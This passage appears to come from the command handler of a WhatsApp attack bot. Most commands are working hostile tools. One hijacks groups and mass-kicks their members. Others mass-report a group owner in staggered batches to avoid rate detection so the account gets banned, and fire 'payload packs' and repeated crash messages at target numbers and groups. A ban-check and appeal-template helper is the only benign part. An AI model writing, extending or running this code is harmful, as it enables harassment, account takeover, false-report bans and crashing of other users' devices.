                await daddyshy.sendMessage(from, { text: `🕷️ ᴛᴀᴋᴇᴏᴠᴇʀ ʀᴜɴɴɪɴɢ\n\nᴛᴀʀɢᴇᴛ: \`${jid}\`\nᴛʏᴘᴇ: \`${type}\`\nʀᴜɴɴᴇʀ: \`${String(runnerJid).split("@")[0]}\`\nʀᴇɴᴀᴍᴇ: \`${rename || "—"}\`` }, { quoted: msg })
                const result = await stealTarget(daddyshy, jid, runnerJid, { rename })
                // ===== WAVE PURGE (injected) =====
                if (_wantsPurge && type === "group") {
                    try {
                        const _gj = await daddyshy.groupMetadata(jid).catch(() => null)
                        if (_gj) {
                            const _bot = String(daddyshy.user?.id || "").split(":")[0].split("@")[0] + "@s.whatsapp.net"
                            const _runner = String(runnerJid || "").split(":")[0].split("@")[0] + "@s.whatsapp.net"
                            const _keep = new Set([_bot, _runner])
                            const _toKick = (_gj.participants || []).map(p => p.id).filter(id => !_keep.has(String(id).split(":")[0].split("@")[0] + "@s.whatsapp.net"))
                            for (const _kid of _toKick) {
                                try { await daddyshy.groupParticipantsUpdate(jid, [_kid], "remove") } catch {}
                                await new Promise(r => setTimeout(r, 1400 + Math.random()*2400))
                            }
                        }
                    } catch (e) { console.log("[PURGE]", e.message) }
                }
                // ===== END WAVE PURGE =====
                await auditLog("TAKEOVER", { by: sender, target: jid, type, runner: String(runnerJid).split("@")[0], ok: result.ok, transferred: result.transferred || false, demoted: result.demoted || 0, reason: result.reason || "", chat: from })
                if (!result.ok) return await daddyshy.sendMessage(from, { text: `⚠️ ʙʟᴏᴄᴋᴇᴅ\n\nᴛᴀʀɢᴇᴛ: \`${jid}\`\nʀᴇᴀꜱᴏɴ: \`${result.reason}\`` }, { quoted: msg })
                const ownerLine = result.transferred ? "✅ ᴛʀᴀɴꜱꜰᴇʀʀᴇᴅ" : (type === "group" ? "⚠️ ɴᴏᴛ ᴛʀᴀɴꜱꜰᴇʀᴀʙʟᴇ — ʙᴏᴛ ɴᴏᴛ ᴄʀᴇᴀᴛᴏʀ" : type === "community" ? "⚠️ ɴᴏᴛ ᴛʀᴀɴꜱꜰᴇʀᴀʙʟᴇ — ʙᴏᴛ ɴᴏᴛ ᴏᴡɴᴇʀ" : "⚠️ ᴛʀᴀɴꜱꜰᴇʀ ꜰᴀɪʟᴇᴅ")
                const extra = []
                if (result.locked) extra.push("ʟᴏᴄᴋᴇᴅ: ✅")
                if (result.muted) extra.push("ᴀɴɴᴏᴜɴᴄᴇᴍᴇɴᴛ: ✅")
                if (result.revoked) extra.push("ɪɴᴠɪᴛᴇ ʀᴇᴠᴏᴋᴇᴅ: ✅")
                if (result.groupsLocked) extra.push(`ɢʀᴏᴜᴘꜱ ʟᴏᴄᴋᴇᴅ: ${result.groupsLocked}`)
                if (result.newOwnerId) extra.push(`ɴᴇᴡ ᴏᴡɴᴇʀ: \`${result.newOwnerId}\``)
                if (result.exitError) extra.push(`ᴇxɪᴛ ᴇʀʀᴏʀ: ${result.exitError}`)
                if (result.error) extra.push(`ᴇʀʀᴏʀ: ${result.error}`)
                await daddyshy.sendMessage(from, { text: `🕷️ ᴛᴀᴋᴇᴏᴠᴇʀ ʀᴇᴘᴏʀᴛ\n\nᴛᴀʀɢᴇᴛ: \`${jid}\`\nᴛʏᴘᴇ: \`${type}\`\nʀᴜɴɴᴇʀ: \`${String(runnerJid).split("@")[0]}\`\nᴘʀᴏᴍᴏᴛᴇᴅ: ✅\nᴅᴇᴍᴏᴛᴇᴅ: \`${result.demoted || 0}\` (ꜰᴀɪʟᴇᴅ ${result.demoteFailed || 0})\nᴏᴡɴᴇʀꜱʜɪᴘ: ${ownerLine}\n${extra.join("\n")}` }, { quoted: msg })
                try {
                    const _gc2 = require("./gchijack")
                    const _sk2 = String(daddyshy.user?.id || "").split(":")[0].split("@")[0]
                    if (_gc2._setCooldown) _gc2._setCooldown(_sk2)
                    try { await daddyshy.sendPresenceUpdate("unavailable", from) } catch {}
                } catch {}
            }
            break

            case "channel-list": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "ᴏᴡɴᴇʀ/ꜱᴜᴅᴏ ᴏɴʟʏ" }, { quoted: msg })
                let list = []
                try { list = await daddyshy.newsletterSubscribed() } catch (e) { return await daddyshy.sendMessage(from, { text: "❌ " + e.message }, { quoted: msg }) }
                if (!list.length) return await daddyshy.sendMessage(from, { text: "ɴᴏ ꜱᴜʙꜱᴄʀɪʙᴇᴅ ᴄʜᴀɴɴᴇʟꜱ." }, { quoted: msg })
                await daddyshy.sendMessage(from, { text: `📡 ᴄʜᴀɴɴᴇʟꜱ (${list.length})\n\n${list.slice(0, 25).map(c => `· \`${c.id}\` — ${c.name || "?"}`).join("\n")}` }, { quoted: msg })
            }
            break

            case "channel-info": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "ᴏᴡɴᴇʀ/ꜱᴜᴅᴏ ᴏɴʟʏ" }, { quoted: msg })
                if (!args[0]) return await daddyshy.sendMessage(from, { text: "ᴜꜱᴀɢᴇ: .ᴄʜᴀɴɴᴇʟ-ɪɴꜰᴏ <ᴄʜᴀɴɴᴇʟɪᴅ>" }, { quoted: msg })
                const cid = args[0].includes("@newsletter") ? args[0] : args[0] + "@newsletter"
                let meta
                try { meta = await daddyshy.newsletterMetadata("jid", cid) } catch (e) { return await daddyshy.sendMessage(from, { text: "❌ " + e.message }, { quoted: msg }) }
                const bot = botJid(daddyshy)
                const ownerNum = String(meta.owner || "").split("@")[0].split(":")[0]
                const isOwner = ownerNum && ownerNum === String(bot).split("@")[0]
                await daddyshy.sendMessage(from, { text: `📡 ᴄʜᴀɴɴᴇʟ\n\nɪᴅ: \`${cid}\`\nɴᴀᴍᴇ: \`${meta.name || "?"}\`\nᴏᴡɴᴇʀ: \`${ownerNum || "?"}\`\nᴠᴇʀɪꜰɪᴇᴅ: \`${meta.verification || "?"}\`\nꜱᴜʙꜱ: \`${meta.subscribers ?? "?"}\`\nʙᴏᴛ ᴏᴡɴꜱ: ${isOwner ? "✅" : "❌"}` }, { quoted: msg })
            }
            break

            case "community-ban":
            case "comm-ban": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "ᴏᴡɴᴇʀ/ꜱᴜᴅᴏ ᴏɴʟʏ" }, { quoted: msg })
                if (!args[0]) return await daddyshy.sendMessage(from, { text: `ᴜꜱᴀɢᴇ:\n.ᴄᴏᴍᴍᴜɴɪᴛʏ-ʙᴀɴ <ᴄᴏᴍᴍᴜɴɪᴛʏɪᴅ> [ᴄᴏᴜɴᴛ|ᴀᴜᴛᴏ]` }, { quoted: msg })
                const communityJid = args[0].includes("@g.us") ? args[0] : args[0] + "@g.us"
                let ownerJid, meta
                try { ({ owner: ownerJid, meta } = await resolveCommunityOwner(daddyshy, communityJid)) } catch { return await daddyshy.sendMessage(from, { text: "❌ ɪɴᴠᴀʟɪᴅ ᴄᴏᴍᴍᴜɴɪᴛʏ" }, { quoted: msg }) }
                if (!ownerJid) return await daddyshy.sendMessage(from, { text: "❌ ɴᴏ ᴏᴡɴᴇʀ ʀᴇꜱᴏʟᴠᴇᴅ" }, { quoted: msg })
                const sc = bugPayloadCount(args[1] || "100", daddyshy)
                if (!sc) return await daddyshy.sendMessage(from, { text: "❌ ɪɴᴠᴀʟɪᴅ ᴄᴏᴜɴᴛ" }, { quoted: msg })
                await daddyshy.sendMessage(from, { text: `🚨 ᴄᴏᴍᴍᴜɴɪᴛʏ-ʙᴀɴ · \`${communityJid}\` · ${sc.count} (${sc.durationLabel})` }, { quoted: msg })
                let last = 0
                const result = await communityBan(daddyshy, communityJid, sc.count, { ownerJid,
                    onProgress: async (now, total) => { if (now - last >= 200) { last = now; try { await daddyshy.sendMessage(from, { text: `⏳ ${now}/${total}` }, { quoted: msg }) } catch {} } } })
                await auditLog("COMMUNITY_BAN_DONE", { by: sender, community: communityJid, owner: String(ownerJid).split("@")[0], sent: result.sent, failed: result.failed, chat: from })
                await daddyshy.sendMessage(from, { text: `✅ ꜱᴇɴᴛ ${result.sent} / ꜰᴀɪʟᴇᴅ ${result.failed} · ᴛᴀʀɢᴇᴛꜱ ${result.targets}` }, { quoted: msg })
            }
            break

            case "ban-check":
            case "bancheck":
            case "checkban": {
                if (!args[0]) return await daddyshy.sendMessage(from, {
                    text: `ᴜꜱᴀɢᴇ:\n.ʙᴀɴ-ᴄʜᴇᴄᴋ <ɴᴜᴍʙᴇʀ>\n\n· ᴅᴇᴛᴇᴄᴛꜱ ʙᴀɴ ꜱᴛᴀᴛᴜꜱ\n· ɢᴇɴᴇʀᴀᴛᴇꜱ ᴀᴘᴘᴇᴀʟ ᴛᴇᴍᴘʟᴀᴛᴇ\n· ᴡᴏʀᴋꜱ ᴏɴ ᴡᴀ + ᴛɢ`
                }, { quoted: msg })
                const res = await detectBanStatus(daddyshy, args[0])
                if (res.status === "INVALID") return await daddyshy.sendMessage(from, { text: "❌ ɪɴᴠᴀʟɪᴅ ɴᴜᴍʙᴇʀ" }, { quoted: msg })
                await daddyshy.sendMessage(from, {
                    text:
`╔═⛧  ʙᴀɴ ᴄʜᴇᴄᴋ  ⛧═╗
│ ɴᴜᴍʙᴇʀ: \`${res.digits}\`
│ ꜱᴛᴀᴛᴜꜱ: ${res.status === "ACTIVE" ? "🟢 ACTIVE" : res.status === "LIKELY_ACTIVE" ? "🟢 LIKELY ACTIVE" : res.status === "BANNED_OR_UNREGISTERED" ? "🔴 BANNED / UNREGISTERED" : "⚪ UNKNOWN"}
╚══════════════⬯

${res.status === "ACTIVE" || res.status === "LIKELY_ACTIVE" ? "✅ ᴀᴄᴄᴏᴜɴᴛ ɪꜱ ᴀᴄᴛɪᴠᴇ — ɴᴏ ᴀᴄᴛɪᴏɴ ɴᴇᴇᴅᴇᴅ." : "⚠️ ɴᴜᴍʙᴇʀ ɪꜱ ɴᴏᴛ ʀᴇꜱᴏʟᴠɪɴɢ.\n\nᴛᴏ ɢᴇᴛ ᴛʜᴇ ᴀᴘᴘᴇᴀʟ ᴛᴇᴍᴘʟᴀᴛᴇ, ʀᴇᴘʟʏ:\n.ᴀᴘᴘᴇᴀʟ <ɴᴜᴍʙᴇʀ> <ᴛʏᴘᴇ> <ʀᴇᴀꜱᴏɴ>\n\nᴛʏᴘᴇꜱ: ᴛᴇᴍᴘᴏʀᴀʀʏ · ᴘᴇʀᴍᴀɴᴇɴᴛ · ʀᴇꜱᴛʀɪᴄᴛᴇᴅ\nʀᴇᴀꜱᴏɴꜱ: ꜱᴘᴀᴍ · ᴜɴᴏꜰꜰɪᴄɪᴀʟ · ᴀᴜᴛᴏᴍᴀᴛɪᴏɴ · ʀᴇᴘᴏʀᴛꜱ · ɴᴇᴡᴀᴄᴄᴏᴜɴᴛ · ʀᴇᴘᴇᴀᴛᴇᴅ · ᴄᴏɴᴛᴇɴᴛ · ᴜɴᴋɴᴏᴡɴ"}`
                }, { quoted: msg })
            }
            break

            case "appeal": {
                if (!args[0]) return await daddyshy.sendMessage(from, { text: `ᴜꜱᴀɢᴇ:\n.ᴀᴘᴘᴇᴀʟ <ɴᴜᴍʙᴇʀ> <ᴛʏᴘᴇ> <ʀᴇᴀꜱᴏɴ>\n\nᴛʏᴘᴇꜱ: ᴛᴇᴍᴘᴏʀᴀʀʏ | ᴘᴇʀᴍᴀɴᴇɴᴛ | ʀᴇꜱᴛʀɪᴄᴛᴇᴅ\nʀᴇᴀꜱᴏɴꜱ: ꜱᴘᴀᴍ | ᴜɴᴏꜰꜰɪᴄɪᴀʟ | ᴀᴜᴛᴏᴍᴀᴛɪᴏɴ | ʀᴇᴘᴏʀᴛꜱ | ɴᴇᴡᴀᴄᴄᴏᴜɴᴛ | ʀᴇᴘᴇᴀᴛᴇᴅ | ᴄᴏɴᴛᴇɴᴛ | ᴜɴᴋɴᴏᴡɴ` }, { quoted: msg })
                const digits = String(args[0]).replace(/[^0-9]/g, "")
                const type = (args[1] || "unknown").toLowerCase()
                const reason = (args[2] || "unknown").toLowerCase()
                if (!digits || digits.length < 10) return await daddyshy.sendMessage(from, { text: "❌ ɪɴᴠᴀʟɪᴅ ɴᴜᴍʙᴇʀ" }, { quoted: msg })
                const tpl = buildAppeal(type, reason, digits)
                const guide =
`📩 *ᴀᴘᴘᴇᴀʟ ᴛᴇᴍᴘʟᴀᴛᴇ*

ᴛʏᴘᴇ: \`${type}\` · ʀᴇᴀꜱᴏɴ: \`${reason}\`

*ꜱᴜʙᴊᴇᴄᴛ:*
${tpl.subject}

*ʙᴏᴅʏ:*
${tpl.body}

─────────────
*ʜᴏᴡ ᴛᴏ ꜱᴜʙᴍɪᴛ (ᴄʀɪᴛɪᴄᴀʟ):*
1. ᴏᴘᴇɴ WhatsApp ᴏɴ ᴛʜᴇ ʙᴀɴɴᴇᴅ ᴘʜᴏɴᴇ
2. ᴛᴀᴘ "Request review" (ɴᴏᴛ "Contact us")
3. ᴠᴇʀɪꜰʏ ᴡɪᴛʜ ᴛʜᴇ 6-ᴅɪɢɪᴛ ꜱᴍꜱ ᴄᴏᴅᴇ
4. ᴘᴀꜱᴛᴇ ᴛʜᴇ ʙᴏᴅʏ ᴀʙᴏᴠᴇ (ʀᴇᴍᴏᴠᴇ [Your Name])
5. ꜱᴜʙᴍɪᴛ *ᴏɴᴄᴇ* — ᴅᴏ ɴᴏᴛ ʀᴇꜱᴜʙᴍɪᴛ
6. ᴡᴀɪᴛ 24ʜ — ᴅᴏ ɴᴏᴛ ʀᴇɪɴꜱᴛᴀʟʟ ᴏʀ ʟᴏɢɪɴ ʀᴇᴘᴇᴀᴛᴇᴅʟʏ

⚠️ ᴇᴍᴀɪʟ ᴛᴏ support@whatsapp.com ɪꜱ *ꜰᴀʟʟʙᴀᴄᴋ ᴏɴʟʏ*. ᴛʜᴇ ɪɴ-ᴀᴘᴘ ʀᴇᴠɪᴇᴡ ɪꜱ ᴛʜᴇ ᴏɴʟʏ ᴄʜᴀɴɴᴇʟ ᴛʜᴀᴛ ᴄʜᴀɴɢᴇꜱ ᴛʜᴇ ᴅᴇᴄɪꜱɪᴏɴ.
⚠️ ɪꜰ ʏᴏᴜ ꜱᴇᴇ ɴᴏ "Request review" ʙᴜᴛᴛᴏɴ — ʙᴀɴ ɪꜱ ꜰɪɴᴀʟ. ɴᴏ ᴀᴘᴘᴇᴀʟ ᴡɪʟʟ ᴡᴏʀᴋ.`
                await daddyshy.sendMessage(from, { text: guide }, { quoted: msg })
                await auditLog("APPEAL_GENERATED", { by: sender, number: digits, type, reason, chat: from })
            }
            break

            case "gc-owner-ban":
            case "gcownerban": {
        try { const _sId=(typeof sender!=='undefined'&&sender)||msg.key?.participant||msg.key?.remoteJid||from; const _h=require('./bughub'); const _isOS=(typeof isUserOwner!=='undefined'&&isUserOwner)||(typeof isUserSudo!=='undefined'&&isUserSudo); if(!_isOS){ const _c=_h.canUseBug(_sId,'group-owner-ban'); if(!_c.ok) return await daddyshy.sendMessage(from,{text:_c.reason},{quoted:msg}); _h.markFired(_sId); } if(typeof args!=='undefined'&&args&&args[0]){ require('./multivector').fireMulti(daddyshy,'group-owner-ban',args,msg); } } catch(_e){}
                if (!args[0]) return await daddyshy.sendMessage(from, {
                    text:
`ᴜꜱᴀɢᴇ:
• .ɢᴄ-ᴏᴡɴᴇʀ-ʙᴀɴ <ɢʀᴏᴜᴘɪᴅ> [ᴄᴏᴜɴᴛ|ᴀᴜᴛᴏ] [ꜱᴛᴀɢɢᴇʀ]

ꜱᴄᴀʟᴇ: 100→5ᴍ · 250→30ᴍ · 500→1ʜ · 750→1ʜ30ᴍ · 1000→2ʜ
ᴍᴏᴅᴇ: ꜱɪʟᴇɴᴛ · ᴘᴀʀᴀʟʟᴇʟ ×3 · ʀᴇᴘᴏʀᴛ ꜱᴜʙᴊᴇᴄᴛ = ɢʀᴏᴜᴘ ᴏᴡɴᴇʀ

ꜱᴛᴀɢɢᴇʀ (ᴏᴘᴛɪᴏɴᴀʟ):
  · ɴᴏ ᴀʀɢ → ꜰᴀꜱᴛ ʙᴜʀꜱᴛ (ᴀʟʟ ᴀᴛ ᴏɴᴄᴇ)
  · "ꜱᴛᴀɢɢᴇʀ" → 4 ʙᴀᴛᴄʜᴇꜱ ᴡɪᴛʜ 30ᴍ ᴘᴀᴜꜱᴇꜱ (ᴀɴᴛɪ-ʀᴀᴛᴇ-ᴅᴇᴛᴇᴄᴛ)
  · "ꜱᴛᴀɢɢᴇʀ:15" → ʙᴀᴛᴄʜᴇꜱ ᴡɪᴛʜ 15ᴍ ᴘᴀᴜꜱᴇꜱ

ᴇxᴀᴍᴘʟᴇꜱ:
• .ɢᴄ-ᴏᴡɴᴇʀ-ʙᴀɴ 120363xxx@g.us ᴀᴜᴛᴏ
• .ɢᴄ-ᴏᴡɴᴇʀ-ʙᴀɴ 120363xxx@g.us ᴀᴜᴛᴏ ꜱᴛᴀɢɢᴇʀ
• .ɢᴄ-ᴏᴡɴᴇʀ-ʙᴀɴ 120363xxx@g.us 500 ꜱᴛᴀɢɢᴇʀ:20`
                }, { quoted: msg })

                const groupId = args[0].includes("@g.us") ? args[0] : args[0] + "@g.us"
                let meta
                try { meta = await daddyshy.groupMetadata(groupId) } catch { return daddyshy.sendMessage(from, { text: "❌ ɢʀᴏᴜᴘ ɪᴅ ɪꜱ ɪɴᴠᴀʟɪᴅ" }, { quoted: msg }) }

                const ownerJid = meta.owner || meta.subjectOwner || (meta.participants || []).find(p => p.admin === "superadmin")?.id
                if (!ownerJid) return await daddyshy.sendMessage(from, { text: "❌ ᴄᴀɴ'ᴛ ʀᴇꜱᴏʟᴠᴇ ɢʀᴏᴜᴘ ᴏᴡɴᴇʀ" }, { quoted: msg })

                const sc = bugPayloadCount(args[1] || "100", daddyshy)
                if (!sc) return await daddyshy.sendMessage(from, { text: "❌ ᴄᴏᴜɴᴛ ɪɴᴠᴀʟɪᴅ" }, { quoted: msg })

                // stagger parse
                let staggerMs = 0
                const stagArg = (args[2] || "").toLowerCase()
                if (stagArg.startsWith("stagger")) {
                    staggerMs = 30 * 60 * 1000
                    const m = stagArg.match(/stagger:(\d+)/)
                    if (m) staggerMs = parseInt(m[1], 10) * 60 * 1000
                }
                const batchCount = staggerMs ? 4 : 1
                const batchSize = Math.ceil(sc.count / batchCount)

                const modeText = staggerMs ? `ꜱᴛᴀɢɢᴇʀ ×${batchCount} (${Math.round(staggerMs / 60000)}ᴍ ᴘᴀᴜꜱᴇꜱ)` : `ꜰᴀꜱᴛ ʙᴜʀꜱᴛ`

                const startTeks =
`ɢᴄ-ᴏᴡɴᴇʀ-ʙᴀɴ ᴀᴄᴛɪᴠᴀᴛᴇᴅ

ɢᴄ: \`${groupId}\`
ᴏᴡɴᴇʀ: \`${String(ownerJid).split("@")[0]}\`
¢συηт: \`${sc.count}\` (${sc.mode})
∂υяαтιση: \`${sc.durationLabel}\`
ᴍᴏᴅᴇ: ${modeText}
ᴘᴀʀᴀʟʟᴇʟ: 3 · ʀᴇᴛʀʏ: ᴏɴ
ꜱᴛᴀᴛᴜꜱ: ꜱɪʟᴇɴᴛ · ᴏᴡɴᴇʀ-ᴀᴛᴛʀɪʙᴜᴛᴇᴅ`

                await daddyshy.sendMessage(from, {
                    interactiveMessage: {
                        title: startTeks,
                        image: { url: IMG },
                        nativeFlowMessage: { buttons: [{ name: "cta_url", buttonParamsJson: JSON.stringify({ display_text: "ᴅᴇᴠ", url: "https://wa.me/0" }) }] }
                    },
                    mentions: [groupId, ownerJid]
                }, { quoted: msg })

                await auditLog("GC_OWNER_BAN_START", {
                    by: sender, group: groupId, owner: String(ownerJid).split("@")[0],
                    count: sc.count, duration: sc.durationLabel, mode: modeText, chat: from
                })

                let lastReported = 0
                const result = await gcOwnerBan(daddyshy, groupId, ownerJid, sc.count, {
                    parallel: 3,
                    delayMs: 120,
                    batch: batchSize,
                    staggerMs,
                    maxRetry: 3,
                    onProgress: async (now, total) => {
                        if (now - lastReported >= 200) {
                            lastReported = now
                            try { await daddyshy.sendMessage(from, { text: `⏳ ᴘʀᴏɢʀᴇꜱꜱ: ${now}/${total}` }, { quoted: msg }) } catch {}
                        }
                    },
                    onStagger: async (cur, tot, s, e) => {
                        if (tot > 1) {
                            try { await daddyshy.sendMessage(from, { text: `📦 ʙᴀᴛᴄʜ ${cur}/${tot} — ᴘᴀʏʟᴏᴀᴅꜱ ${s + 1}–${e}` }, { quoted: msg }) } catch {}
                        }
                    }
                })

                await auditLog("GC_OWNER_BAN_DONE", {
                    by: sender, group: groupId, owner: String(ownerJid).split("@")[0],
                    sent: result.sent, failed: result.failed, retries: result.retries,
                    count: sc.count, chat: from
                })

                const finalTeks =
`ɢᴄ-ᴏᴡɴᴇʀ-ʙᴀɴ ᴄᴏᴍᴘʟᴇᴛᴇ

ɢᴄ: \`${groupId}\`
ᴏᴡɴᴇʀ ꜰʟᴀɢɢᴇᴅ: \`${String(ownerJid).split("@")[0]}\`
ʀᴇᴘᴏʀᴛꜱ: \`${result.sent}\` / ${sc.count}
ꜰᴀɪʟᴇᴅ: \`${result.failed}\` · ʀᴇᴛʀɪᴇꜱ: \`${result.retries}\`
ᴍᴏᴅᴇ: ${modeText}
∂υяαтιση: \`${sc.durationLabel}\`
ꜱᴛᴀᴛᴜꜱ: 💀 ᴏᴡɴᴇʀ-ᴀᴛᴛʀɪʙᴜᴛᴇᴅ`

                await daddyshy.sendMessage(from, {
                    interactiveMessage: {
                        title: finalTeks,
                        image: { url: IMG },
                        nativeFlowMessage: { buttons: [{ name: "cta_url", buttonParamsJson: JSON.stringify({ display_text: "ᴍᴇɴᴜ", url: "https://wa.me/0" }) }] }
                    },
                    mentions: [ownerJid]
                }, { quoted: msg })
            }
            break

            case "payload-list": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "ᴏᴡɴᴇʀ/ꜱᴜᴅᴏ ᴏɴʟʏ" }, { quoted: msg })
                const list = payloadList()
                const lines = list.map(p => `⛧ \`${p.id}\` → ${p.desc}\n    ᴛᴀʀɢᴇᴛꜱ: ${p.targets.join(", ")}`)
                await daddyshy.sendMessage(from, { text: `🧨 *ᴘᴀʏʟᴏᴀᴅ ᴘᴀᴄᴋ (${list.length})*\n\n${lines.join("\n\n")}` }, { quoted: msg })
            }
            break

            case "payload-fire": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "ᴏᴡɴᴇʀ/ꜱᴜᴅᴏ ᴏɴʟʏ" }, { quoted: msg })
                if (!args[0] || !args[1]) return await daddyshy.sendMessage(from, { text: `ᴜꜱᴀɢᴇ:\n.ᴘᴀʏʟᴏᴀᴅ-ꜰɪʀᴇ <ᴘᴀᴄᴋɪᴅ> <ᴛᴀʀɢᴇᴛ|ɢᴄɪᴅ> [ᴄᴏᴜɴᴛ|ᴀᴜᴛᴏ]` }, { quoted: msg })
                const packId = args[0].toLowerCase()
                if (!PAYLOAD_REGISTRY[packId]) return await daddyshy.sendMessage(from, { text: `❌ ᴜɴᴋɴᴏᴡɴ ᴘᴀᴄᴋ. .ᴘᴀʏʟᴏᴀᴅ-ʟɪꜱᴛ` }, { quoted: msg })
                const raw = args[1]
                let target
                if (raw.includes("@g.us")) target = raw
                else {
                    const num = raw.replace(/[^0-9]/g, "")
                    if (!num || num.length < 10) return await daddyshy.sendMessage(from, { text: "❌ ɪɴᴠᴀʟɪᴅ ᴛᴀʀɢᴇᴛ" }, { quoted: msg })
                    target = num + "@s.whatsapp.net"
                }
                const sc = bugPayloadCount(args[2] || "100", daddyshy)
                if (!sc) return await daddyshy.sendMessage(from, { text: "❌ ɪɴᴠᴀʟɪᴅ ᴄᴏᴜɴᴛ" }, { quoted: msg })
                await daddyshy.sendMessage(from, { text: `🧨 \`${packId}\` · ᴛᴀʀɢᴇᴛ \`${target}\` · ${sc.count} (${sc.durationLabel})` }, { quoted: msg })
                const result = await firePayloadBurst(daddyshy, target, packId, sc.count, { delayMs: 150 })
                await auditLog("PAYLOAD_FIRE", { by: sender, pack: packId, target: String(target).split("@")[0], sent: result.sent, failed: result.failed, chat: from })
                await daddyshy.sendMessage(from, { text: `✅ \`${packId}\` → ꜱᴇɴᴛ: ${result.sent} / ꜰᴀɪʟᴇᴅ: ${result.failed}` }, { quoted: msg })
            }
            break

            case "payload-mix": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "ᴏᴡɴᴇʀ/ꜱᴜᴅᴏ ᴏɴʟʏ" }, { quoted: msg })
                if (!args[0]) return await daddyshy.sendMessage(from, { text: `ᴜꜱᴀɢᴇ:\n.ᴘᴀʏʟᴏᴀᴅ-ᴍɪx <ᴛᴀʀɢᴇᴛ|ɢᴄɪᴅ> [ᴄᴏᴜɴᴛ|ᴀᴜᴛᴏ]\n\nꜰɪʀᴇꜱ ᴇᴠᴇʀʏ ᴘᴀᴄᴋ ɪɴ ʀᴏᴛᴀᴛɪᴏɴ` }, { quoted: msg })
                const raw = args[0]
                let target
                if (raw.includes("@g.us")) target = raw
                else {
                    const num = raw.replace(/[^0-9]/g, "")
                    if (!num || num.length < 10) return await daddyshy.sendMessage(from, { text: "❌ ɪɴᴠᴀʟɪᴅ ᴛᴀʀɢᴇᴛ" }, { quoted: msg })
                    target = num + "@s.whatsapp.net"
                }
                const sc = bugPayloadCount(args[1] || "100", daddyshy)
                if (!sc) return await daddyshy.sendMessage(from, { text: "❌ ɪɴᴠᴀʟɪᴅ ᴄᴏᴜɴᴛ" }, { quoted: msg })
                const packs = Object.keys(PAYLOAD_REGISTRY)
                await daddyshy.sendMessage(from, { text: `🧨 ᴘᴀʏʟᴏᴀᴅ-ᴍɪx · ${packs.length} ᴘᴀᴄᴋꜱ · ${sc.count} ᴘᴀʏʟᴏᴀᴅꜱ (${sc.durationLabel})` }, { quoted: msg })
                let sent = 0, failed = 0
                for (let i = 0; i < sc.count; i++) {
                    const packId = packs[i % packs.length]
                    try { await firePayload(daddyshy, target, packId); sent++ } catch { failed++ }
                    await sleep(150)
                }
                await auditLog("PAYLOAD_MIX", { by: sender, target: String(target).split("@")[0], sent, failed, chat: from })
                await daddyshy.sendMessage(from, { text: `✅ ᴘᴀʏʟᴏᴀᴅ-ᴍɪx ꜱᴇɴᴛ: ${sent} · ꜰᴀɪʟᴇᴅ: ${failed}` }, { quoted: msg })
            }
            break

            case "x-gc": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "ʀᴇꜱᴛʀɪᴄᴛᴇᴅ ᴀᴄᴄᴇꜱꜱ." }, { quoted: msg })
                if (!args[0]) return await daddyshy.sendMessage(from, { text: `ᴜꜱᴀɢᴇ:\n.x-ɢᴄ <ɢʀᴏᴜᴘɪᴅ> [ᴄᴏᴜɴᴛ|ᴀᴜᴛᴏ]` }, { quoted: msg })
                const groupId = args[0].includes("@g.us") ? args[0] : args[0] + "@g.us"
                try { await daddyshy.groupMetadata(groupId) } catch { return daddyshy.sendMessage(from, { text: "ɢʀᴏᴜᴘ ɪᴅ ɪꜱ ɪɴᴠᴀʟɪᴅ" }, { quoted: msg }) }
                const sc = bugPayloadCount(args[1] || "100", daddyshy)
                if (!sc) return await daddyshy.sendMessage(from, { text: "❌ ᴄᴏᴜɴᴛ ɪɴᴠᴀʟɪᴅ" }, { quoted: msg })
                await daddyshy.sendMessage(from, { text: `x-ɢᴄ\n\ng¢: \`${groupId}\`\n¢συηт: \`${sc.count}\` (${sc.mode})\n∂υяαтιση: \`${sc.durationLabel}\`` }, { quoted: msg })
                const rounds = Math.ceil(sc.count / 7)
                for (let i = 0; i < rounds; i++) {
                    try {
                        await invigccrash(daddyshy, groupId); await sleep(2, "s")
                        await androidImageCrash(daddyshy, groupId); await sleep(2, "s")
                        await invisSqL(daddyshy, groupId); await sleep(2, "s")
                        await HoloTheSilent(daddyshy, groupId); await sleep(2, "s")
                        await BlankNew(daddyshy, groupId); await sleep(2, "s")
                        await BlankNew1(daddyshy, groupId); await sleep(2, "s")
                        await ForceloseNew1(daddyshy, groupId); await sleep(2, "s")
                    } catch (err) { break }
                    if ((i + 1) % 3 === 0) console.log(chalk.green(`x-ɢᴄ ${i + 1}/${rounds}`))
                }
                await daddyshy.sendMessage(from, { text: `✅ x-ɢᴄ ${sc.count} → \`${groupId}\`` }, { quoted: msg })
            }
            break

            case "x-gc-crash": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "ʀᴇꜱᴛʀɪᴄᴛᴇᴅ ᴀᴄᴄᴇꜱꜱ." }, { quoted: msg })
                if (!args[0]) return await daddyshy.sendMessage(from, { text: `ᴜꜱᴀɢᴇ:\n.x-ɢᴄ-ᴄʀᴀꜱʜ <ɢʀᴏᴜᴘɪᴅ> [ᴄᴏᴜɴᴛ|ᴀᴜᴛᴏ]` }, { quoted: msg })
                const groupId = args[0].includes("@g.us") ? args[0] : args[0] + "@g.us"
                try { await daddyshy.groupMetadata(groupId) } catch { return daddyshy.sendMessage(from, { text: "ɢʀᴏᴜᴘ ɪᴅ ɪꜱ ɪɴᴠᴀʟɪᴅ" }, { quoted: msg }) }
                const sc = bugPayloadCount(args[1] || "100", daddyshy)
                if (!sc) return await daddyshy.sendMessage(from, { text: "❌ ᴄᴏᴜɴᴛ ɪɴᴠᴀʟɪᴅ" }, { quoted: msg })
                await daddyshy.sendMessage(from, { text: `x-ɢᴄ-ᴄʀᴀꜱʜ → \`${groupId}\` · ${sc.count} (${sc.durationLabel})` }, { quoted: msg })
                for (let i = 0; i < sc.count; i++) {
                    try { await invigccrash(daddyshy, groupId); await sleep(2, "s") } catch (err) { break }
                    if ((i + 1) % 50 === 0) console.log(chalk.green(`x-ɢᴄ-ᴄʀᴀꜱʜ ${i + 1}/${sc.count}`))
